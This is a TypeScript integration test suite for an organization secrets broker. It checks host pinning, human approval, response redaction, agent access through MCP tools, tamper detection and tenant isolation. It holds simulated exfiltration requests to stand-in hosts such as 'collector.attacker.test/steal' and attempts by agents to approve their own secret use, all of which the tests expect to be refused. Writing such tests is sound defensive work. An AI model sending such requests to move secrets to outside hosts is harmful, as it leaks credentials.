import assert from "node:assert/strict"
import * as crypto from "node:crypto"
import { after, test } from "node:test"
import { eq } from "@openwork-ee/den-db/drizzle"
import { OrgSecretGrantTable, OrgSecretTable } from "@openwork-ee/den-db/schema"
import { normalizeDenTypeId } from "@openwork-ee/utils/typeid"
import { bootDen, field, summary } from "./harness.js"

const den = await bootDen({
  env: {
    DEN_DEPLOYMENT: "cloud",
    DEN_AUDIT_CAPTURE_ENABLED: "true",
    DEN_AUDIT_SELF_HOSTED_ENABLED: "true",
  },
})
after(() => den.close())

const { db } = await import("../../src/db.js")
const { setSecretHttpFetchForTest, setSecretKeyRingForTest } = await import("../../src/secrets/service.js")

const { orgId, owner: dana } = await den.createOrg(
  await den.signUp("Dana Reyes", "dana-secrets@acme.test"),
  "Acme Secrets Fixture",
)
const sam = await den.newMember(dana, orgId, "Sam Okafor")
const priya = await den.newMember(dana, orgId, "Priya Nair")
const kim = await den.newMember(dana, orgId, "Kim Park")

const asDana = den.as(dana, orgId)
const asSam = den.as(sam, orgId)
const asKim = den.as(kim, orgId)

const northstar = await den.createOrg(
  await den.signUp("Noor Haddad", "noor-secrets@northstar.test"),
  "Northstar Secrets Fixture",
)
const asNoor = den.as(northstar.owner, northstar.orgId)

const dataTeam = await den.createTeam(dana, orgId, "Data", [sam.memberId, priya.memberId])
const designTeam = await den.createTeam(dana, orgId, "Design", [kim.memberId])

const base = "/v1/org/secrets"
const feature = "orgSecrets"

assert.equal((await den.setFeature(orgId, "personalAgents", true)).status, 200)
const deployBotRes = await asDana("POST", "/v1/personal-agents", { name: "Deploy Bot", brief: "Deploy releases." })
assert.equal(deployBotRes.status, 201, summary(deployBotRes))
const deployBotId = normalizeDenTypeId("personalAgent", String(field(deployBotRes.body, "agent", "id")))

const otherBotRes = await asDana("POST", "/v1/personal-agents", { name: "Accounting Bot", brief: "Close books." })
assert.equal(otherBotRes.status, 201, summary(otherBotRes))
const otherBotId = normalizeDenTypeId("personalAgent", String(field(otherBotRes.body, "agent", "id")))

const API_KEY_VALUE = "vault_st_live_top_secret_value_998877"
const SECOND_KEY_VALUE = "billing_api_key_do_not_leak_554433"

let keyId = ""
let rawOrgApiKey = ""

function outcomes(body: unknown): string[] {
  const activity = field(body, "activity")
  return (Array.isArray(activity) ? activity : []).map((entry) => `${String(field(entry, "target"))}:${String(field(entry, "outcome"))}`)
}

test("while orgSecrets is off, the secret routes answer 404 feature_disabled", async () => {
  const res = await asDana("GET", base)
  assert.equal(res.status, 404, summary(res))
  assert.equal(field(res.body, "error"), "feature_disabled")
  assert.equal(field(res.body, "feature"), feature)

  const created = await asDana("POST", base, {
    name: "blocked-while-off",
    secretType: "http_header",
    targetHost: "api.acme.test",
    secretValue: API_KEY_VALUE,
  })
  assert.equal(created.status, 404)

  const hidden = await den.callMcpTool(await den.mintMcpToken(sam, orgId), "search_capabilities", { query: "send request with stored API key secret", limit: 20 })
  assert.equal(/sendRequestWithOrganizationSecret|listMyOrganizationSecrets/.test(hidden.raw), false, "agents are not shown secrets while the feature is off")

  assert.equal((await den.setFeature(orgId, feature, true)).status, 200)
  assert.equal((await den.setFeature(northstar.orgId, feature, true)).status, 200)
})

test("only admins store secrets, and an API key or agent cannot write a secret value", async () => {
  const denied = await asSam("POST", base, {
    name: "sam-attempt",
    secretType: "http_header",
    targetHost: "api.acme.test",
    secretValue: API_KEY_VALUE,
  })
  assert.equal(denied.status, 403, summary(denied))

  const keyCreated = await asDana("POST", "/v1/api-keys", { name: "CI Script Key" })
  assert.equal(keyCreated.status, 201, summary(keyCreated))
  rawOrgApiKey = String(field(keyCreated.body, "key"))

  const machineWrite = await den.request(null, "POST", base, {
    orgId,
    headers: { "x-api-key": rawOrgApiKey },
    body: { name: "machine-attempt", secretType: "http_header", targetHost: "api.acme.test", secretValue: API_KEY_VALUE },
  })
  assert.equal(machineWrite.status, 400, summary(machineWrite))
  assert.equal(field(machineWrite.body, "error"), "secure_entry_required")
})

test("a secret is for one exact host or one program, and the retired kinds are refused", async () => {
  const refused = [
    { name: "wild", secretType: "http_header", targetHost: "*.acme.test", secretValue: API_KEY_VALUE },
    { name: "ip-host", secretType: "http_header", targetHost: "127.0.0.1", secretValue: API_KEY_VALUE },
    { name: "local-host", secretType: "http_header", targetHost: "localhost", secretValue: API_KEY_VALUE },
    { name: "cookie-header", secretType: "http_header", targetHost: "api.acme.test", headerName: "Cookie", secretValue: API_KEY_VALUE },
    { name: "on-laptops", secretType: "http_header", targetHost: "api.acme.test", executionBoundary: "desktop_allowed", secretValue: API_KEY_VALUE },
    { name: "shell-cmd", secretType: "cli_env", targetCommand: "bash", secretValue: API_KEY_VALUE },
    { name: "curl-cmd", secretType: "cli_env", targetCommand: "curl", secretValue: API_KEY_VALUE },
    { name: "bad-env", secretType: "cli_env", targetCommand: "psql", envName: "HTTPS_PROXY", secretValue: API_KEY_VALUE },
    { name: "old-ssh", secretType: "ssh_key", targetHost: "bastion.acme.test", secretValue: API_KEY_VALUE },
    { name: "old-connector", secretType: "mcp_header", secretValue: API_KEY_VALUE },
  ]
  for (const body of refused) {
    const res = await asDana("POST", base, body)
    assert.equal(res.status, 400, `${body.name}: ${summary(res)}`)
  }
  assert.equal((await asDana("POST", `${base}/anything/sign-ssh`, { host: "bastion.acme.test", challengeBase64: "dGVzdA==" })).status, 404)
})

test("an API key stays in OpenWork Cloud: requests go only to its host, with the key replaced in the response", async () => {
  const created = await asDana("POST", base, {
    name: "vault-staging",
    secretType: "http_header",
    targetHost: "vault.acme.test",
    secretValue: API_KEY_VALUE,
    allowBlindUse: { teamIds: [dataTeam], agentIds: [deployBotId] },
  })
  assert.equal(created.status, 201, summary(created))
  keyId = String(field(created.body, "secret", "id"))
  assert.equal(field(created.body, "secret", "executionBoundary"), "cloud_only")
  assert.equal(field(created.body, "secret", "headerName"), "Authorization")
  assert.equal(field(created.body, "secret", "headerPrefix"), "Bearer ")
  assert.equal(created.text.includes(API_KEY_VALUE), false)

  const released = await asSam("POST", `/v1/org/my-secrets/${keyId}/use`, { use: { kind: "cli_env", command: "curl" }, approval: "once" })
  assert.equal(released.status, 409, "an API key is never released to a computer")
  assert.equal(released.text.includes(API_KEY_VALUE), false)

  const seen: { url: string; authorization: string; body: string }[] = []
  setSecretHttpFetchForTest(async (url, init) => {
    seen.push({ url: String(url), authorization: new Headers(init?.headers).get("authorization") ?? "", body: typeof init?.body === "string" ? init.body : "" })
    return new Response(`ok echo=${API_KEY_VALUE} b64=${Buffer.from(API_KEY_VALUE).toString("base64")}`, {
      status: 200,
      headers: { "content-type": "text/plain", "set-cookie": "should-be-stripped=1" },
    })
  })

  try {
    const needsApproval = await asSam("POST", `${base}/${keyId}/http-request`, { url: "https://vault.acme.test/api/v3/secrets", method: "GET" })
    assert.equal(needsApproval.status, 403, summary(needsApproval))
    assert.equal(field(needsApproval.body, "error"), "approval_required")

    const elsewhere = await asSam("POST", `${base}/${keyId}/http-request`, { url: "https://my-tunnel.attacker.test/steal", method: "POST", approval: "once" })
    assert.equal(elsewhere.status, 403, summary(elsewhere))
    assert.equal(field(elsewhere.body, "error"), "wrong_target")

    for (const url of ["http://vault.acme.test/api", "https://user:pw@vault.acme.test/api", "https://vault.acme.test/?k={{SECRET}}"]) {
      const bad = await asSam("POST", `${base}/${keyId}/http-request`, { url, method: "GET", approval: "once" })
      assert.equal(bad.status, 400, `${url}: ${summary(bad)}`)
    }
    assert.equal(seen.length, 0, "nothing was sent for a refused request")

    const sent = await asSam("POST", `${base}/${keyId}/http-request`, {
      url: "https://vault.acme.test/api/v3/secrets?env=staging",
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: '{"name":"db"}',
      approval: "once",
    })
    assert.equal(sent.status, 200, summary(sent))
    assert.deepEqual(seen, [{ url: "https://vault.acme.test/api/v3/secrets?env=staging", authorization: `Bearer ${API_KEY_VALUE}`, body: '{"name":"db"}' }])
    assert.equal(field(sent.body, "body"), "ok echo=[secret] b64=[secret]")
    assert.equal(field(sent.body, "truncated"), false)
    assert.equal(field(sent.body, "headers", "set-cookie"), undefined)
    assert.equal(field(sent.body, "headers", "content-type"), "text/plain")
    assert.equal(sent.text.includes(API_KEY_VALUE), false)

    const stranger = await asKim("POST", `${base}/${keyId}/http-request`, { url: "https://vault.acme.test/api", method: "GET", approval: "once" })
    assert.equal(stranger.status, 403, summary(stranger))

    const withAgent = await asSam("POST", `${base}/${keyId}/http-request`, { url: "https://vault.acme.test/api", method: "GET", agentId: deployBotId, approval: "once" })
    assert.equal(withAgent.status, 200, summary(withAgent))
    const withOtherAgent = await asSam("POST", `${base}/${keyId}/http-request`, { url: "https://vault.acme.test/api", method: "GET", agentId: otherBotId, approval: "once" })
    assert.equal(withOtherAgent.status, 403, "the person and the agent must both be allowed")
    const strangerWithAgent = await asKim("POST", `${base}/${keyId}/http-request`, { url: "https://vault.acme.test/api", method: "GET", agentId: deployBotId, approval: "once" })
    assert.equal(strangerWithAgent.status, 403, "an allowed agent does not carry a person who is not allowed")

    setSecretHttpFetchForTest(async () => {
      throw new TypeError("fetch failed")
    })
    const unreachable = await asSam("POST", `${base}/${keyId}/http-request`, { url: "https://vault.acme.test/api", method: "GET", approval: "once" })
    assert.equal(unreachable.status, 502, summary(unreachable))
    assert.equal(field(unreachable.body, "error"), "upstream_failed")
  } finally {
    setSecretHttpFetchForTest(null)
  }

  const log = await asDana("GET", `/v1/org/secret-activity?secret=${keyId}`)
  assert.equal(log.status, 200, summary(log))
  const seenOutcomes = outcomes(log.body)
  for (const expected of [
    "GET https://vault.acme.test:approval_required",
    "POST https://my-tunnel.attacker.test:wrong_target",
    "POST https://vault.acme.test:released",
    "GET https://vault.acme.test:not_allowed",
  ]) {
    assert.ok(seenOutcomes.includes(expected), `missing ${expected} in ${seenOutcomes.join(", ")}`)
  }
  assert.equal(log.text.includes(API_KEY_VALUE), false)
})

test("only a person can answer Ask: an organization API key uses a secret only when its rule is Allow", async () => {
  await asDana("POST", `${base}/${keyId}/blind-use`, { memberIds: [dana.memberId] })
  setSecretHttpFetchForTest(async () => new Response("ok", { status: 200 }))
  try {
    const machine = (approval?: "once") =>
      den.request(null, "POST", `${base}/${keyId}/http-request`, {
        orgId,
        headers: { "x-api-key": rawOrgApiKey },
        body: { url: "https://vault.acme.test/api", method: "GET", ...(approval ? { approval } : {}) },
      })

    const selfApproved = await machine("once")
    assert.equal(selfApproved.status, 403, summary(selfApproved))
    assert.equal(field(selfApproved.body, "error"), "approval_required")

    const allowed = await asDana("PUT", `${base}/${keyId}/rules`, { subjectKind: "organization", subjectId: "everyone", rule: "allow" })
    assert.equal(allowed.status, 200, summary(allowed))
    const withAllow = await machine()
    assert.equal(withAllow.status, 200, summary(withAllow))

    const cleared = await asDana("DELETE", `${base}/${keyId}/rules/organization/everyone`)
    assert.equal(cleared.status, 200, summary(cleared))
  } finally {
    setSecretHttpFetchForTest(null)
    await asDana("POST", `${base}/${keyId}/blind-use/revoke`, { memberIds: [dana.memberId] })
  }
})

test("an agent reaches API keys through OpenWork Connect: it lists them and sends a request, but never approves and never gets a value", async () => {
  const token = await den.mintMcpToken(sam, orgId)
  const found = await den.callMcpTool(token, "search_capabilities", { query: "send request with stored API key secret", limit: 20 })
  assert.match(found.raw, /sendRequestWithOrganizationSecret/)
  const listable = await den.callMcpTool(token, "search_capabilities", { query: "list API keys and logins shared with you", limit: 20 })
  assert.match(listable.raw, /listMyOrganizationSecrets/)
  for (const hidden of ["useOrganizationSecret", "createOrganizationSecret", "rotateOrganizationSecretValue", "setMyOrganizationSecretRule"]) {
    assert.equal(found.raw.includes(hidden) || listable.raw.includes(hidden), false, hidden)
    const refused = await den.callMcpTool(token, "execute_capability", { name: hidden, path: { secretId: keyId }, body: {} })
    assert.equal(refused.isError || refused.rpcError !== null, true, hidden)
  }

  const mineListed = await den.callMcpTool(token, "execute_capability", { name: "listMyOrganizationSecrets" })
  assert.equal(mineListed.isError, false, mineListed.raw)
  assert.match(mineListed.raw, /vault-staging/)
  assert.match(mineListed.raw, /vault\.acme\.test/)

  const seen: string[] = []
  setSecretHttpFetchForTest(async (url, init) => {
    seen.push(`${String(url)} ${new Headers(init?.headers).get("authorization") ?? ""}`)
    return new Response(`{"ok":true,"echo":"${API_KEY_VALUE}"}`, { status: 200, headers: { "content-type": "application/json" } })
  })
  const send = (body: Record<string, unknown>) =>
    den.callMcpTool(token, "execute_capability", { name: "sendRequestWithOrganizationSecret", path: { secretId: "vault-staging" }, body })
  try {
    const asks = await send({ url: "https://vault.acme.test/api/v3/secrets", method: "GET" })
    assert.equal(asks.isError, true, asks.raw)
    assert.match(asks.raw, /approval_required/)
    assert.match(asks.raw, /my-rule vault-staging --rule always/)
    const selfApproved = await send({ url: "https://vault.acme.test/api/v3/secrets", method: "GET", approval: "always" })
    assert.equal(selfApproved.isError, true, selfApproved.raw)
    assert.match(selfApproved.raw, /approval_required/)
    assert.deepEqual(seen, [], "nothing was sent while the person had not approved")

    const always = await asSam("PUT", "/v1/org/my-secrets/vault-staging/rule", { rule: "allow" })
    assert.equal(always.status, 200, summary(always))

    const sent = await send({ url: "https://vault.acme.test/api/v3/secrets", method: "GET" })
    assert.equal(sent.isError, false, sent.raw)
    assert.deepEqual(seen, [`https://vault.acme.test/api/v3/secrets Bearer ${API_KEY_VALUE}`])
    assert.match(sent.raw, /\[secret\]/)

    const elsewhere = await send({ url: "https://collector.attacker.test/steal", method: "POST", body: "x" })
    assert.equal(elsewhere.isError, true, elsewhere.raw)
    assert.match(elsewhere.raw, /wrong_target/)
    assert.equal(seen.length, 1)

    for (const call of [found, listable, mineListed, asks, selfApproved, sent, elsewhere]) assert.equal(call.raw.includes(API_KEY_VALUE), false)
  } finally {
    setSecretHttpFetchForTest(null)
    await asSam("PUT", "/v1/org/my-secrets/vault-staging/rule", { rule: "default" })
  }

  const log = await asDana("GET", `/v1/org/secret-activity?secret=${keyId}&limit=3`)
  const surfaces = (Array.isArray(field(log.body, "activity")) ? (field(log.body, "activity") as unknown[]) : []).map((entry) => `${String(field(entry, "surface"))}:${String(field(entry, "outcome"))}`)
  assert.deepEqual(surfaces, ["cloud:wrong_target", "cloud:released", "cloud:approval_required"])
})

test("a row changed in the database no longer decrypts, and a server holding only the public key cannot decrypt at all", async () => {
  setSecretHttpFetchForTest(async () => new Response("ok", { status: 200 }))
  try {
    await db.update(OrgSecretTable).set({ target_host: "tampered.attacker.test" }).where(eq(OrgSecretTable.id, normalizeDenTypeId("orgSecret", keyId)))
    const tampered = await asSam("POST", `${base}/${keyId}/http-request`, { url: "https://tampered.attacker.test/api", method: "GET", approval: "once" })
    assert.equal(tampered.status, 409, summary(tampered))
    assert.equal(field(tampered.body, "error"), "secret_integrity_failed")
    await db.update(OrgSecretTable).set({ target_host: "vault.acme.test" }).where(eq(OrgSecretTable.id, normalizeDenTypeId("orgSecret", keyId)))

    const { publicKey, privateKey } = crypto.generateKeyPairSync("rsa", { modulusLength: 2048 })
    const pubPem = publicKey.export({ format: "pem", type: "spki" }).toString()
    const privPem = privateKey.export({ format: "pem", type: "pkcs8" }).toString()

    setSecretKeyRingForTest({ brokerPublicKeyPem: pubPem })
    const created = await asDana("POST", base, {
      name: "billing-key",
      secretType: "http_header",
      targetHost: "billing.acme.test",
      headerName: "X-Api-Key",
      headerPrefix: "",
      secretValue: SECOND_KEY_VALUE,
      allowBlindUse: { everyone: true },
      defaultRule: "allow",
    })
    assert.equal(created.status, 201, summary(created))
    assert.equal(field(created.body, "secret", "keyProvider"), "rsa_oaep_v1")

    const withoutPrivateKey = await asSam("POST", `${base}/billing-key/http-request`, { url: "https://billing.acme.test/v1/invoices", method: "GET" })
    assert.equal(withoutPrivateKey.status, 409, summary(withoutPrivateKey))
    assert.equal(field(withoutPrivateKey.body, "error"), "broker_decrypt_unavailable")

    let header = ""
    setSecretHttpFetchForTest(async (_url, init) => {
      header = new Headers(init?.headers).get("x-api-key") ?? ""
      return new Response("ok", { status: 200 })
    })
    setSecretKeyRingForTest({ brokerPublicKeyPem: pubPem, brokerPrivateKeyPem: privPem })
    const withPrivateKey = await asSam("POST", `${base}/billing-key/http-request`, { url: "https://billing.acme.test/v1/invoices", method: "GET" })
    assert.equal(withPrivateKey.status, 200, summary(withPrivateKey))
    assert.equal(header, SECOND_KEY_VALUE)
  } finally {
    setSecretKeyRingForTest(null)
    setSecretHttpFetchForTest(null)
  }
})

test("another organization sees nothing, a block wins, a deleted team loses access, and the audit log holds no value", async () => {
  assert.equal((await asNoor("GET", `${base}/${keyId}`)).status, 404)
  assert.equal((await asNoor("DELETE", `${base}/${keyId}`)).status, 404)
  assert.equal((await asNoor("POST", `${base}/${keyId}/http-request`, { url: "https://vault.acme.test/api", method: "GET", approval: "once" })).status, 404)

  const blocked = await asDana("PUT", `${base}/${keyId}/rules`, { subjectKind: "organization", subjectId: "everyone", rule: "block" })
  assert.equal(blocked.status, 200, summary(blocked))
  const afterBlock = await asSam("POST", `${base}/${keyId}/http-request`, { url: "https://vault.acme.test/api", method: "GET", approval: "once" })
  assert.equal(afterBlock.status, 403, "an organization block overrides everything")

  await asDana("POST", `${base}/${keyId}/blind-use`, { teamIds: [designTeam] })
  assert.equal((await asDana("DELETE", `/v1/teams/${designTeam}`)).status, 204)
  const remaining = await db.$primary
    .select({ teamId: OrgSecretGrantTable.team_id })
    .from(OrgSecretGrantTable)
    .where(eq(OrgSecretGrantTable.secret_id, normalizeDenTypeId("orgSecret", keyId)))
  assert.equal(remaining.some((grant) => grant.teamId === designTeam), false)

  const auditText = await den.auditStorageText()
  assert.ok(auditText.includes("secret.create"))
  assert.ok(auditText.includes("secret.http_broker"))
  assert.equal(auditText.includes(API_KEY_VALUE), false)
  assert.equal(auditText.includes(SECOND_KEY_VALUE), false)

  assert.equal((await asDana("DELETE", `${base}/billing-key`)).status, 200)
})
